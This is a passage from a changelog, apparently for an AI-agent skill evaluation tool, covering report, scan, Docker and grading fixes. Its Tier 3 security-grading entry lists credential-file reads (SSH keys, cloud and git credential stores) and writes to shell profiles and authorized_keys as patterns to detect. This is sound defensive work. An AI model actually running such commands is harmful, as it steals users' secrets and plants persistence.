  help, version and install commands recorded that way, like the same command
  written as text.

### Documentation

- The 0.8.0 entry for refused `claude-code` attempts said the arm reports its
  coverage error, but `tier3 evaluate` does not print that error by default.
  After one refusal in 20 cases with 3 attempts each, the arm lacks complete
  attempt coverage, the run's `result.json` records
  `Scored attempt coverage is 59/60`, and `tier3 evaluate` exits 1, as does
  `validate --block-on-agent-eval`. `tier3 evaluate --verbose` lists the
  refused trial. Before 0.8.0, on a route that serves the fallback model, such
  as the Anthropic API, that model finished such an attempt and it was scored.
  Rerun the arm on another model with `--agent-model claude-code=MODEL`; the
  model is chosen per agent, not per case.

- The 0.8.0 entry for Tier 2 shared review blocks said a short text repeated
  under long headings stays inline. Once a cluster is over budget, heading
  length does not affect which repeated bodies are shared: the heading line
  stays with every occurrence either way, so a short body under short headings
  stays inline too.

- The 0.8.0 entry for capitalized `HTTP` method prose left out three forms
  that 0.8.0 still flags: a method word before a backtick word, such as an
  inline code span, as before a `$VAR` word; a Markdown table row with an
  `HTTP` word in any cell, because `|` reads as a pipe; and `HTTP PUT` right
  after a `;`, which starts a new command.

- Reports & Results now explains the completed-agent result in Tier 3 reports.
  When one of several agents fails, the HTML report and `tier3-benchmark.md`
  show the best agent's score when that agent's evidence is complete and mark
  it as needing attention, while the run stays failed and has no whole-run
  score. The new section says when an agent qualifies, how recovered timeout
  attempts are shown, and that the HTML lift card still shows the best agent's
  lift. The results tree now lists `tier3-benchmark.md`, which every Tier 3
  run, from `tier3 evaluate` or a `validate` run that includes Tier 3, writes
  as a pair with `report.html`, and the live evaluation guide says when its
  verdict table applies and links to the new section.

### Fixed

- Harbor local mode keeps exclusion and filtered download archives inside the
  allowed run directory, so pinned Harbor 0.25 transfers copy selected file
  contents without granting host `/tmp` access. Filters retain exact protected
  paths, and failed scans or unsafe destinations leave outputs untouched.

- Configure CLI stdout to replace characters that its encoding cannot
  represent, so reports and root help complete on legacy Windows code pages.
  JSON dataset previews and validation output preserve Unicode values, using
  readable characters when the output encoding supports them and escapes otherwise.

- Required Tier 3 judges recheck their wall-time deadline before accepting a
  result, including when a dependency or logging handler swallowed the timeout
  exception. Expired calls remain scoreless errors and restore their caller's
  deadline context.

- `skillevaluator view` no longer asks the LLM again when it regenerates a
  missing `report.html` for a Tier 3 run that saved its report feedback in
  `result.json`. The regenerated report shows the conclusions,
  recommendations, and suggestions that run produced, makes no LLM call, and
  reuses the run's `what_to_fix.json` when it has one. It also takes the run's
  duration and any Harbor log links recorded in `result.json`, which the 0.8.0
  rebuild left out. In 0.8.0 the Insights judge and the what-to-fix writer ran
  again: with a provider configured that cost tokens and could change the
  advice, without one the run's saved LLM advice was dropped, and either way
  `what_to_fix.json` was overwritten. Feedback saved by 0.6.0 or earlier has
  no per-case verdict, so the regenerated report adds the verdict and lists
  the case fixes as its recommendations and suggestions, without the LLM, as a
  new report does. A run that saved no feedback still has its feedback
  rebuilt, with the LLM when a provider is configured, and its
  `what_to_fix.json` rewritten.

- Generated Tier 3 images now build when any staged skill declares packages
  in `apt-packages.txt`. The generated `apt-get install` line ended the base
  package list with `\ \`, so the shell passed apt-get a package named " "
  and the build failed with `Unable to locate package`. This affected the
  shared eval base image, generated task Dockerfiles and the default
  Dockerfile for native Harbor tasks.

- Public MCP URL probes handle modern SDK client and stream APIs while retaining
  checked-address connections, header grants, response limits, and bounded
  cleanup. Redirect responses are refused before SDK-level redirect handling.
  Isolated wheel tests cover SDK 1.28.1 and 2.3.0; the supported Tier 3 dependency
  range remains unchanged.

- Apply the existing MCP declaration policy to native Harbor task environments
  before staging. Preserve approved `$VAR` header references by converting them
  to Harbor 0.25's `${VAR}` form in generated task TOML, without changing source
  declarations or agent JSON configuration.

- Validate native verifier and step-verifier MCP references against their
  verifier environment grants, retaining agent grants for agent servers and
  the legacy default when no separate verifier grants are supplied. Invalid
  declarations provide field/type and `${VAR}` hints without echoing values.

- Keep local `/logs/artifacts`, `HARBOR_LOGS_DIR/artifacts`, and
  `HARBOR_ARTIFACTS_DIR` on the same private staging tree. Artifact collection
  preserves source files and retained role logs; local whole-log-tree transfers
  fail before modifying their destination.

- With default or default-plus-custom grading, a Tier 3 task image now fails
  to build when `python3 -I` cannot import the verifier's packages: idna,
  openai, ragas or boto3. This happens, for example, when a custom Dockerfile
  sets `ENV PIP_USER=1`, or when the packages are reachable only through
  `PYTHONPATH`. The build-time import check ran plain `python`, which sees
  those locations. `test.sh` runs the verifier as `python3 -I`, which does not.
  Such images built, and then every trial's verifier failed on `import idna`,
  or the goal-accuracy judge fell back from RAGAS to the custom judge when only
  ragas was hidden. The check now runs as `python3 -I`. `custom_only` grading
  never runs that verifier, so its images no longer run the check.

- Repository CI can opt in to reviewed, per-skill SkillSpector baselines from
  the PR or merge request's target revision. Policy files from the proposed
  changes cannot approve their own exceptions.

- The `ci/gitlab/skill-evaluation.yml` template honors `TMPDIR` for temporary
  scan reports and defaults to `/tmp`.

- `skillevaluator validate` on a target with no skill, rules, workflows, or
  plugin, such as an ordinary source repository, no longer fails Tier 1 with
  three `No skills found` errors and exit 1 when every content scan passes.
  When `--type auto` detects the type as `unknown`, the `schema`, `version`,
  and `quality` checks are now recorded as not applicable, never as passes:
  the terminal summary and the HTML report count them as N/A, and the JSON
  and Markdown reports list them as skipped with a `not applicable` reason.
  The JSON report of every such run adds a root `tier1_applicability` object.
  The content scans still run with their unrestricted scope, so a real
  finding still fails the run; such a run is never eligible for publication.
  A target folder whose own `SKILL.md`, `workflow-rules.mdc`,
  `agent_plugin.yaml`/`.yml`, or `.claude-plugin/plugin.json` is mis-cased
  (such as `Skill.md`) or a dangling symlink still fails its manifest checks,
  and `--type skill` still validates the target as a skill.

- The unknown-artifact CLI guidance links to the published content-types documentation route.

- Security checks preserve authored evaluation files and their findings while
  excluding generated outputs. Fully inspected skills with only missing-path
  reference caveats retain visible warnings instead of an incomplete-scan
  failure; actual coverage gaps and analyzer failures still block.

- PII findings clarify that required author attribution is accepted while
  duplicate contact addresses need removal, replacement, or a reviewed waiver.

- Docker OpenCode containers no longer get the distribution `nodejs` and
  `npm` packages from agent setup, except on Alpine images, and generated
  images now include `procps`. Before, OpenCode, the default agent with NVIDIA
  Build, installed Debian's Node.js and npm with `apt-get` in every trial and
  then its own Node.js with nvm, and Claude Code installed `procps` (for
  `pgrep`) in every trial. Both took time from the 360-second agent setup
  timeout, and a package mirror error failed the trial. Like Claude Code and
  Codex containers since 0.6.0, OpenCode containers on Debian-based images now
  have no `gcc`, `g++`, or `make`, and OpenCode's Node.js is on `PATH` only for
  the OpenCode process and the commands it runs, including its stdio MCP
  servers. Skills whose scripts, tasks, or verifier need these tools, or whose
  stdio MCP servers need `gcc`, `g++`, or `make`, must install them through
  `scripts/apt-packages.txt` or a custom `evals/environment/Dockerfile`.
  Generated images rebuild once for the new package list: the per-task images,
  or the shared base image when `harbor.base_image_mode` is `reuse`.

- A `tier3 evaluate --skip-with-skill` run with two or more agents now records
  the dataset-size status in `result.json` and the `tier3 evaluate` summary. It
  is taken from the agent with the best baseline score, as in the reports.

- `rubric-eval` now asks the judge once more, naming the problem, when its
  reply is not valid JSON or its criterion evidence cannot be scored: a
  criterion is missing, repeated or unknown, or has a score outside 0 to 10 or
  a pass flag that is not a boolean. In 0.8.0 the first such reply failed
  Tier 1 with a HIGH `llm_invalid_response` or `llm_unavailable` finding; now
  only a second one does. The LLM client still retries transient provider
  errors as set by `SKILL_EVAL_LLM_MAX_RETRIES`; a request that still fails
  after those retries, a refusal or a truncated reply is not asked again. The
  JSON report records `judge_attempts`, the number of times the judge was
  asked (1, or 2 after a rejected reply, not counting the client's retries),
  in the skill's `rubric_eval` success detail or `llm_*` finding and, for a
  single skill, also in the `rubric_eval` object. It is left out when the
  first request fails, for example with no provider configured. Rejection
  diagnostics redact judge-supplied credentials before shortening the reason,
  and collapse whitespace and controls to printable single-line text in logs,
  retry notes and final invalid-response findings and summaries.

- A default Tier 3 run with a baseline can reach a PASS or NEUTRAL publication
  verdict in BENCHMARK.md again. The baseline arm has no skill under test, so
  it records `skill_execution` and `skill_efficiency` as not applicable and has
  no Discoverability or Efficiency baseline. The publication check treated
  those two dimensions as missing evidence and compared Skill Lift with the
  five-dimension score, so those cards said INCOMPLETE instead. Discoverability
  and Efficiency now count as not applicable for the baseline when it recorded
  their skill metrics that way, and Skill Lift is checked over the dimensions
  both arms scored. On the card those two rows say `baseline N/A` instead of
  `baseline not run`. Any other missing or inconsistent baseline still makes
  the card INCOMPLETE.

- `BENCHMARK.md` no longer publishes an Overall uplift that disagrees with
  `lift.json` and the JSON, HTML, Markdown and terminal reports when a metric is
  N/A in only one arm. The Overall row now shows the two scores the published
  Skill Lift subtracts, which the canonical report records per agent as
  `lift_overall`, and notes when they differ from the arm overall scores. A
  cross-format test reconciles Overall and lift across every output of one run.

- The `dependency` check now reports each pip-audit and Safety advisory as a
  `DEPENDENCY` finding named by its advisory ID, at the requirements file and
  line, or the `pyproject.toml`, that pins the package. In 0.8.0 an advisory
  was only an error string such as `[CVE-HIGH] pyyaml==5.3: ...`: it failed
  the run, but JSON `findings`, the severity counts and SARIF results left it
  out, and a policy overlay could not change its severity. The finding
  metadata binds the scanned version to the declared exact pin, or marks a
  Safety advisory that matches no audited pin `unbound`, and records the
  advisory source, fixed versions, aliases, and a runtime, dev, test, docs, or
  build role from the requirements file name or optional group. Safety's
  severity now also comes from the CVSS object it prints with an API key, so
  a CVSS 9.8 advisory is `critical` and fails the run, and a score that is
  not a number from 0 to 10 is skipped; in 0.8.0 that object stopped the
  check with an `AttributeError`. A Safety advisory that
  pip-audit already reported under the same ID or CVE is not repeated. Safety
  JSON with a null `severity` or a top-level list, and a pip-audit advisory
  with a null `severity`, no longer stop the check with an `AttributeError`.
  A Safety `advisory` that is a number or null no longer stops it with a
  `TypeError`, and one that is an object no longer stops it with a
  `KeyError`. A pin on the line after a comment line that ends in a
  backslash is now audited; in 0.8.0 it was read as part of the comment, even
  though `pip install -r` installs it. A critical advisory does not stop a
  folder run before the remaining skills are audited. Line numbers in
  findings and warnings now count only line breaks an editor shows, so
  `--hash` continuation lines or a form feed before a pin no longer shift
  them. For every check, the CLI report now lists warnings that no finding
  repeats next to the findings, the Markdown report does so for an
  `INCOMPLETE` check without an error, escaping HTML in them as it does in
  errors, and a policy overlay that changes a finding's severity keeps those
  warnings, so the reason a scan is `INCOMPLETE` stays visible.

- Tier 3 dataset summaries honor explicit `should_trigger` routing labels before
  legacy `expected_skill` values. Report insights distinguish unavailable trial
  scores from scored attempts that miss the pass threshold. Dataset snapshots
  use schema 1.1; valid schema 1.0 snapshots retain their original datasets and
  integrity checks, with corrected summaries projected without rewriting files.

- The JSON report of `skillevaluator validate`, `tier1` or `tier2` on one skill
  folder lists that skill in `skills` and under its author in `contributors`.
  A clean run with a narrowed check list, such as `--checks schema`, has no
  finding path or quality score to name the skill by, so the report listed one
  skill per check ID (`manifest_exists`, `frontmatter_valid` and so on). It
  now uses the folder's name. The `BENCHMARK.md` of a run without a recorded
  Tier 3 version, such as `--tiers 1`, now records the evaluator version
  instead of `Evaluator version: not recorded (legacy or non-live result)`; a
  version recorded by a Tier 3 run still wins.

- `skillevaluator tier1 .` and `tier2 .`, run from inside the skill folder, name
  the skill in the JSON `skills` and `contributors` lists, as `tier1 <folder>`
  does. The report took the name from the path as typed, which is empty for
  `.`, so a clean run with a narrowed check list, such as `--checks pii`,
  listed no skill or one skill per check ID. The JSON that CI retains records
  the skill's path relative to the repository root as `target_path`, no longer
  the absolute path of the runner's workspace.

- Tier 3 improvement recommendations respect each case's expected skill routing:
  passing negative controls no longer inherit activation-loss advice from positive
  cases, while failed negatives retain task, environment, and run-error diagnostics.
  The dataset snapshot is read once per recommendation pass across all cases and agents.

- Tier 2 includes qualifying shell comment blocks at end of file in context
  deduplication. Previously those blocks disappeared unless a blank line or
  code followed them, which could hide repeated guidance across shell files.
- Tier 3 decodes the native Codex `exec` wrappers that Codex 0.161.0 emits:
  inline `text(await tools.NAME(...))`, single-quoted string literals, and
  literal `Promise.allSettled` batches rendered by an indexed `for`, indexed
  `forEach`, or `forEach(text)`. Multi-call wrappers decode only when each call
  owns its own JSON record of the outer output; dynamic arguments, shadowed
  bindings, unsupported renderers, and missing, extra, reordered, or truncated
  records, including duplicate JSON keys, remain unsupported. A nonzero exit
  code or rejected promise in a record is graded as a failure. This restores
  security and skill-execution scoring for those wrappers instead of the
  neutral fallback.

- All-tier CI retains Tier 2's native reports as advisory while preserving
  failed and incomplete evaluation outcomes. GitHub `ci status` validates the
  pinned evaluation and feedback configuration before reporting readiness,
  including malformed YAML and missing approval inputs. Candidate onboarding
  pins include the reviewed CI fixes and matching runtime metadata.
  Use the verified released Tier 1 image so valid multi-valued `metadata.domain`
  fields also work in new all-tier consumers.

- Private native Claude Code staging keeps the source client's skill
  declarations: Codex paths that Codex ignores are no longer copied into the
  staged `plugin.json` (where Claude Code rejected or loaded them), and
  undotted Cursor skill roots become `./` paths Claude Code accepts.

- Tier 3 security grading now finds credential reads and protected-file writes
  however the path names the home directory: `/home/<user>`, `/Users/<user>`,
  `/root`, `$HOME`, `${HOME}`, `~user`, or `C:\Users\<user>`, also with `//`,
  `/./`, or `dir/..` segments. In 0.8.0, `cat /home/agent/.ssh/id_rsa`,
  `cat $HOME/.ssh/id_rsa`, a `Read` of `/home/agent/.ssh/id_rsa`, and
  `echo x >> /home/agent/.bashrc` scored Security 1.0, because only the
  literal `~/` and `/root/` forms matched; they now score 0.0. More
  credential stores are checked (`~/.aws/config`,
  `~/.azure`, `~/.kube/config`, `~/.docker/config.json`, `~/.netrc`,
  `~/.git-credentials`, `~/.config/gh/hosts.yml`, `~/.pypirc`, `~/.npmrc`); as
  with `~/.ssh`, a command that only names one, such as
  `kubectl --kubeconfig ~/.kube/config get pods`, now scores 0.0 too. Writes
  to `~/.bash_profile`, `~/.zprofile`, `~/.config/fish/config.fish`,
  `~/.ssh/authorized_keys`, `~/.gitconfig`, and the Claude Code, Codex, and
  OpenCode settings in the home directory are checked as well. A shell
  command writes one of these files, or a home spelling of a file 0.8.0
  already protected, when the file is the target of a redirection, `tee`, or
  `sed -i`, so reads such as `cat ~/.gitconfig 2>/dev/null` and
  `source ~/.bashrc && cp dist/app.js "$OUT_DIR/"` keep 1.0. As 0.8.0 does
  for `~/.bashrc`, text that only holds such a write also scores 0.0, such as
  a here-document that writes a README containing `echo x >> ~/.zprofile`.
  The 0.8.0 rule for `~/.bashrc`, `/etc/sudoers`, and the other files it
  protected is unchanged and still runs first, so every command that scored
  0.0 in 0.8.0 still does. Both the host checker and the bundled Harbor
  verifier apply the fix.

- Treat empty and placeholder `expected_script` values as no script expectation,
  and ignore placeholder-only expected behavior entries when grading datasets.

- Tier 3 security findings no longer keep credentials from the agent's
  commands, the user prompt, or the agent's response in their `evidence`,
  which is saved in `skill_evaluator_reward.json`, the collected results, and
  the reports. In 0.8.0 a sensitive-path or sensitive-file-write finding stored
  the whole command or tool input, such as
  `echo 'export OPENAI_API_KEY=...' >> ~/.bashrc`; destructive-command,
  prompt-injection, and refusal findings stored their text unmasked; and
  network findings masked only known key shapes, so a `curl -u user:password`
  value was kept. Path findings now record the protected entry they matched,
  such as `~/.bashrc`, and the longest one when several match, so a write to
  `/etc/profile.d/npm.sh` records `/etc/profile.d`. The other findings mask, as
  a best effort, private key blocks, URL user info (also a password that holds
  an `@`), `Authorization`, API-key, and `Cookie` header values (including
  quoted and shell-escaped cookie values), credential flags and assignments
  (also a double-quoted value with an escaped quote, and a value on a
  backslash-continued line), `.netrc` passwords, and common token prefixes, and
  keep the rest of the command readable; a backslash-newline is joined, as in a
  shell, so a continued command shows as one line. A credential in another
  form, such as a `.pgpass` line, can still appear. Scores are unchanged.
  Because path findings name the entry, the without-skill baseline comparison
  now matches them by entry: a with-skill write to `~/.bashrc` is attributed to
  the baseline prompt or environment when the baseline also wrote to
  `~/.bashrc`, whatever each command wrote. Both the host checker and the
  bundled Harbor verifier apply the fix.

- Read JSON, JSONL and YAML evaluation datasets as UTF-8 so Unicode prompts and
  answers load correctly on hosts with a non-UTF-8 default text encoding.

- Grader qualification resolves verifier source paths before provenance hashing,
  so source-directory aliases (including macOS `/tmp`) retain the same relative
  file identities and hashes while files outside the source root are rejected.

- A Tier 1 security scan no longer stops as `INCOMPLETE` with `skillspector
  JSON field 'analysis_completeness' reports incomplete analysis (status
  'partial')` when the skill's instructions name a file that SkillSpector did
  not scan, such as a file the skill writes at run time or a source file
  elsewhere in the repository. SkillSpector v2.12.0 to v2.13.3 record such a
  reference as a nonfatal `reference_missing` row, and v2.10 and v2.11 as
  `reference_unresolved`. When these references are the report's only gaps, or
  the only gaps besides accepted referenced images, the scan now passes with a
  warning that names the file and line of up to three of them. A v2.13.3
  report whose only gaps are such references, which the missing-path reference
  caveat above accepts from the report alone, now also has to meet the
  conditions below whenever the scan has a known target, as through
  `validate`, `tier1` or `security-scan`, and it keeps that caveat instead of
  this warning. Each row must be in a regular, single-link file that the
  report lists once and that is inside the skill and not reached through a
  symlink, and the report's `references` list must record a `missing`
  reference on that line. The line must not name a symlink, a file the report
  does not list, a directory left out of the scanned copy, such as `versions/`
  or `node_modules/`, anything in it, or a directory that holds any of these,
  also after Markdown escapes, character references and percent-escapes are
  decoded, or through a shell glob, expansion or quotes, a zsh group, numeric
  range, globbing flag or `EXTENDED_GLOB` operator, a bash extended glob, a
  cmd.exe `^` escape, variable or batch parameter such as `%DIR%`, `!DIR!` or
  `%~dp0`, a PowerShell backtick escape, a `\` separator or a Windows 8.3
  short name such as `NODE_M~1`. Only that line is read, and a command in it
  is not run, so a name on another line or one that a command prints, such as
  the output of a span in backticks, is not detected: the check keeps an
  instruction that names a left-out file `INCOMPLETE`, but does not catch a
  skill written to hide one. Inside `.git`, Git's own files and directories,
  such as `HEAD`, `config` or `refs`, do not count, but hooks other than
  `*.sample` templates and any other file there do. A lone file such as
  `SKILL.md` is scanned on its own, so a line that names a file beside it
  keeps the scan `INCOMPLETE`. Tier 3 output in the default
  `<skill>/evals/results` location, such as `results`, `report.html` or
  `summary.json`, or with `--harbor-keep-jobs` a copy of every bundled file,
  counts as not inspected too, so a line that names it keeps the scan
  `INCOMPLETE` after a Tier 3 run, although it passed before. Keeping results
  outside the skill with `--results-dir` or `SKILLEVALUATOR_RESULTS_DIR`
  avoids that. Every missing reference in a skill scanned on its own inside a
  folder or plugin, such as `security-scan` or `validate` on a folder of
  skills, or `validate` on a plugin, also keeps that skill's scan
  `INCOMPLETE`. A reference that matches several bundled files
  (`reference_unresolved` from v2.12.0), a fatal or other ledger row, an
  uninspected file, a degraded analyzer, a limitation, or fewer findings
  counted after filtering than before still leaves the scan `INCOMPLETE`.
  Every missing reference must match an accepted ledger location; ambiguous
  references, unknown completeness fields and truncated evidence remain
  `INCOMPLETE`. Nonfatal exclusions must name real uninspected paths. Line
  checks retain standalone shell wildcards and recognize escaped spaces, and
  accepted-reference warnings survive static/LLM finding deduplication. A
  refused reference includes a short acceptance hint and documentation link.

- Estimate Tier 1 instruction tokens from the parsed Markdown body, so `---`
  inside YAML values or comments does not count frontmatter as instructions.
  Body separators without valid frontmatter no longer produce a spurious estimate.

- A Tier 1 security scan with SkillSpector v2.13.4 or later no longer stops as
  `INCOMPLETE` with `skillspector JSON field 'analysis_completeness.status' is
  not recognized` when the skill's instructions name a file that the skill
  does not bundle. These releases report such a scan as
  `complete_with_caveats` instead of `partial`. SkillEvaluator now accepts the
  caveats under the same conditions as the missing references above and shows
  the same missing-reference warning, and checks the report's findings as in
  any other complete scan. A caveat that fails one of those conditions, such
  as a line that names a file left out of the scanned copy, leaves the scan
  `INCOMPLETE` and, as for a `partial` report, still reports the findings.
  Unlike the v2.13.3 missing-path reference caveat, these caveats are never
  accepted from the report alone, so they leave a scan without a known target
  `INCOMPLETE`, and an accepted report carries no
  `skillspector_reference_caveats` entry. A report with that status and no
  caveat, or with a caveat that is not a nonfatal `reference_missing` row in
  phase `reference_resolution`, is not trusted: the scan is `INCOMPLETE`
  without its findings, as with `complete_with_caveats` from an earlier
  release.

- A PII finding no longer keeps its `evidence_sha256` after CI redaction masks
  a credential inside the value the finding reports. In 0.8.0 the finding kept
  the digest of the unmasked value, so anyone holding the redacted report could
  confirm a guess for the masked part. Redaction now removes a digest that no
  longer matches the reported value.

- Truncated `--llm-verify` replies with no complete verdicts no longer claim an
  answering model. Complete verdicts still retain their model, and other LLM
  parsers can still accept an empty result as complete evidence.

- Tier 2 context deduplication now checks each chat-LLM verdict before it
  becomes a finding. When present, the confidence must be a JSON number from 0
  to 1, and the rationale and suggestion must be strings of at most 8,192
  characters; a missing confidence still reads as 0, and a missing rationale or
  suggestion as empty. In 0.8.0 any value that `float()` accepted was used: a
  confidence of `85` or `true` made a HIGH finding, and the string `"NaN"` made
  a MEDIUM finding whose `NaN` confidence then stopped the JSON and SARIF
  reports from rendering. A list or object in a text field reached the finding
  unchanged. Such a reply now counts as a failed analysis, so the scan is
  reported as incomplete, like any other malformed reply. The checks apply to
  every verdict, including `INTENTIONAL_DETAIL` and `RELATED_BUT_DISTINCT`,
  which never become findings: a skill that passed on 0.8.0 with such a reply,
  for example one with a `null` suggestion or a `"0.9"` string confidence, is
  now reported as incomplete, and so is a `DUPLICATE` reply with a `"0.9"`
  confidence, which made a HIGH finding in 0.8.0.

- Tier 2 context deduplication now accepts more content chunks per skill. With
  NVIDIA Build's default embedding model (`nvidia/nemotron-3-embed-1b`, 2,048
  dimensions) and the OpenAI-compatible default
  (`nvidia/nvidia/nemotron-3-embed-1b`, the same model) the limit is now 724
  chunks, and with OpenAI's default `text-embedding-3-small` (1,536
  dimensions) it is 836. All three were 512. In 0.8.0 a skill with more than
  512 chunks stopped the scan as incomplete with `chunk_count_limit`, and
  `validate` exited 1 because Tier 2 gates by default. The chunk ceiling is now
  1,024 and the scalar-comparison budget 536,346,624, so embeddings of up to
  1,024 dimensions reach all 1,024 chunks. At 3,072 dimensions the limit is now
  591, and at 4,096 it is 512, up from 418 and 362. A skill above its width's
  limit but within 1,024 chunks, such as 725 to 1,024 chunks with either
  2,048-dimensional default, now stops after the first embedding batch with
  `scalar_comparison_limit` instead of before any embedding request with
  `chunk_count_limit`. It is still reported as incomplete, with the same exit
  code. The cluster member limit follows the chunk ceiling to 1,024. The most
  clustering work one skill can need doubles with the budget, and the most
  embedding input it can send doubles with the ceiling, from 512 to 1,024
  texts (724 with either 2,048-dimensional default).

- Tier 3 HTML evaluator cards now say when a judge metric's lift left out cases
  whose arms were scored by different judge models, for example after a judge
  fallback in one arm. The arm scores keep those cases, so a card could show
  Baseline 0.20 and With skill 0.50 next to a -0.40 lift with nothing
  explaining the gap. The card now notes `Lift leaves out 1 case scored by
  different judge models; the arm scores include it.`, or says that no
  comparable result remains when the card has no lift, and labels those cases
  `Left out of lift: different judge models` in its per-trial evidence. In the
  canonical JSON the evaluator records the count in `lift_excluded_cases`, its
  card lists the cases in `comparison_basis`, and the matching evidence entries
  carry `comparison_excluded: true`. Scores and lift are unchanged.

- Tier 2 context deduplication now numbers `SHARED CONTENT n` blocks from the
  most repeated text, ties in first-seen order, instead of in first-seen order
  alone. In 0.8.0 a text repeated hundreds of times could get block 10 or later,
  whose references are one character longer. The cluster's request could then
  stay over 64,000 characters and stop the scan as incomplete with
  `llm_prompt_size_limit`, although numbering that text first would have brought
  it within budget. The texts to share are now chosen together to save the most
  characters: a text that saves only a few characters stays inline when sharing
  it would push another text past block 9 and cost more than it saves.

- Tier 2 deduplication no longer rescans a shell script once per function
  header. In 0.8.0 each `name() {` header without a closing brace walked the
  rest of the script, and line numbers were counted from the start of the file
  for every function, so chunking grew with the square of the script's size: a
  53 KiB script of such headers took about 20 seconds, and a 1 MiB one could
  take hours. Braces and line breaks are now indexed in one pass. Python files
  are also split into lines once instead of once per function or class. Chunk
  text and line ranges are unchanged.

- Tier 3 **Measured Agent Resources** no longer count idle or user time as LLM
  seconds when timing is inferred from step timestamps and an agent step with
  tool calls is followed by a user or system step. The whole gap up to that
  step, minus the measured tool time, was charged to the model, so a step with a
  1 s tool call, followed 38 s later by a user step, added 37 LLM seconds. Only
  the agent's next step shows when the model finished with the tool output, so
  such a trial now has no LLM or tool seconds and, like other unmeasured trials,
  leaves its arm's LLM and tool totals `N/A` (`null` in JSON). Native ATIF
  timing is unchanged.

- Tier 3 reports no longer say `baseline not run` for an agent whose baseline
  arm ran but failed, for example after one baseline attempt hit the agent
  timeout. `BENCHMARK.md` now shows that agent's with-skill scores as
  `90.0% — baseline incomplete (1 of 2 attempts scored); uplift unavailable`,
  or `baseline unavailable` when no baseline attempt scored, and keeps
  `baseline not run` for a skipped baseline. An **Agent coverage** list under
  the score table names each failed arm, including a failed with-skill arm,
  with its scored and expected attempts and the first Harbor exception type in
  words, such as `agent timeout error`; the Tier 3 row of the tier status
  table names the agent and arm. The JSON payload records the same facts in
  `coverage_notices`, which the HTML report shows under
  **Agent coverage notes** and the full terminal report
  (`validate --verbose` or `-r cli`) prints in the Tier 3 block, also when
  Tier 3 is non-blocking. The compact default `validate` view leaves them to
  the HTML and JSON reports and `BENCHMARK.md`. A failed arm still fails the
  agent and the run, and the notes say so.

- Tier 3 standard judges under `LLM_JUDGE_RETRY_POLICY=strict` with Bedrock
  as the provider no longer label a Bedrock error that the policy treats as an
  unavailable model, such as throttling, a missing or inaccessible model, or
  an unreachable endpoint, as `Public provider call failed`. Where such an
  error is reported, in a failed judge's `evaluation_errors` reason and in the
  `problem` of its `judge_attempts.json` entry, it now reads
  `Bedrock request failed`, like a Bedrock error that ends the judge and like
  the default `legacy` policy.

- The interactive Tier 3 progress view (`--progress rich`, or `auto` in a
  terminal) now keeps one height for the whole run, so redraws no longer leave
  repeated or jumbled table frames. The Provider and Run plan rows show a
  placeholder until the plan resolves, each row is one line that ends in an
  ellipsis when its value is too long, and stages fill a fixed number of rows,
  at least six and one per agent, showing the most recently updated. The agent
  models, provider and run plan are printed in full above the table whenever
  they change, and the table left on screen when the run ends lists every
  stage, with its full detail when the Detail column is at least 20 columns
  wide. A stopping agent's detail now starts with the second Ctrl+C hint, so a
  cut row still shows it. The view redraws only on progress events and
  heartbeats, no longer also from Rich's own refresh thread. If drawing fails,
  including a terminal write that would block, the table keeps its last frame
  with running stages still shown as running, a line says that the run
  continues, and no further progress is shown for that run; the final results
  still print. When the terminal also refuses that line, or the write that
  shows the cursor again, a line saying that the run went on is printed and
  the cursor is shown when the run ends. Frames the terminal refused are
  dropped then, so they are never drawn over output printed since. Before, a
  failure on the heartbeat thread ended that thread with a traceback and left
  the view active without updating elapsed times, and a failure on the
  caller's thread marked the running stages as failed.

- The Tier 3 terminal summary now shows `N/A`, not `NO SCORE`, as the Skill
  Lift of an evaluator or dimension that is N/A in either arm, as the Markdown
  and HTML reports already do. Most runs with a baseline hit this: Skill
  Execution, Efficiency and Discoverability are N/A in a baseline with no
  skill it could activate, `behavior_check` is N/A when the cases have no
  `assertions` (legacy `expected_behavior`), and `accuracy` and
  `goal_accuracy` when they have no `expected_output` (legacy
  `ground_truth`). In a baseline-only run (`--skip-with-skill`) the lift of
  every other row now reads `skipped`, as the docs and the Markdown report
  say. A lift that is missing for another reason still reads `NO SCORE`. The
  HTML report's Per-Evaluator Drill-Down now shows `N/A`, with the reason on
  hover, instead of `—` for a metric a trial recorded as N/A. The reports'
  reasons for an N/A Accuracy, Goal Accuracy or Behavior Check now name the
  dataset fields `expected_output` and `assertions` before their legacy names.

- Tier 3 no longer scores a with-skill skill metric `1.0` when the eval case
  gives it nothing to score. `skill_efficiency` (Efficiency) is now N/A for a
  negative case, such as the one `create-eval-dataset --full` writes, and both
  `skill_execution` (Discoverability) and `skill_efficiency` are N/A for a case
  that is not negative and names no `expected_skill`, such as a legacy case
  without `expected_skill` and `should_trigger`. The same holds in a baseline
  arm that stages a skill the case could activate. The trial overall, pass@k
  and the arm's averages leave N/A metrics out, so absolute with-skill scores
  of these cases change: a negative case scoring 1.0 on Security and
  Discoverability and 0.8 on Correctness and Effectiveness now has an overall
  of 0.90, not 0.92. If no case is a positive case that names an
  `expected_skill`, for example when every case is negative, Efficiency has no
  with-skill score and the agent cannot PASS; Discoverability has none either
  unless some case is negative. A trial without a trajectory keeps these
  metrics N/A too. A positive case with no tool calls still scores `0.0`, and
  Skill Lift is unchanged when the baseline has no skill it could activate,
  because both metrics are already N/A there. The HTML report now explains a
  with-skill N/A skill metric by the eval case, not by a missing skill, and a
  multi-step trial's collected reward keeps the N/A reason its steps' verifier
  recorded.

- The per-arm Tier 3 applicability table reflects negative-case Efficiency N/A
  and the expected-skill requirement for positive-case skill metrics.

- Tier 3 baseline N/A explanations cover case-level applicability when a staged
  skill is available, including negative cases, instead of claiming no skill is
  installed. Dimension tooltips use the same explanation as evaluator summaries.

- `skillevaluator tier3 feedback` now writes the evaluated skill's directory
  (known from `--skill` or a run in the skill's `evals/results`) as its name and
  the home directory as `~` in the evidence it sends to the LLM, so an error
  naming the skill's `SKILL.md` no longer shows its local path. A copied run's
  path starting with `~user/` or `$HOME/` is now also replaced with the run ID.
  Path masking now leaves a URL unchanged, even when its query or fragment names
  a local path, unless its scheme is `file:` or ends in `+file:`, such as
  `git+file:`. The URL ends at whitespace, a quote, `<`, `>`, a backtick, `^`,
  `{`, `|`, `}`, or an ANSI escape, at a `\n`, `\r`, or `\t` escape, and before
  an absolute path or another scheme after a `,` or `;` (also with a name such
  as `LOG=` or `--find-links=`) or a Markdown `](`, so a run, skill, or home
  path after it in minified JSON, on the next line of an escaped env dump, or in
  a `,`- or `;`-separated list is still masked, and so is a `file:` URL after
  it. A Windows path in a URL is kept, also with a folder whose name starts with
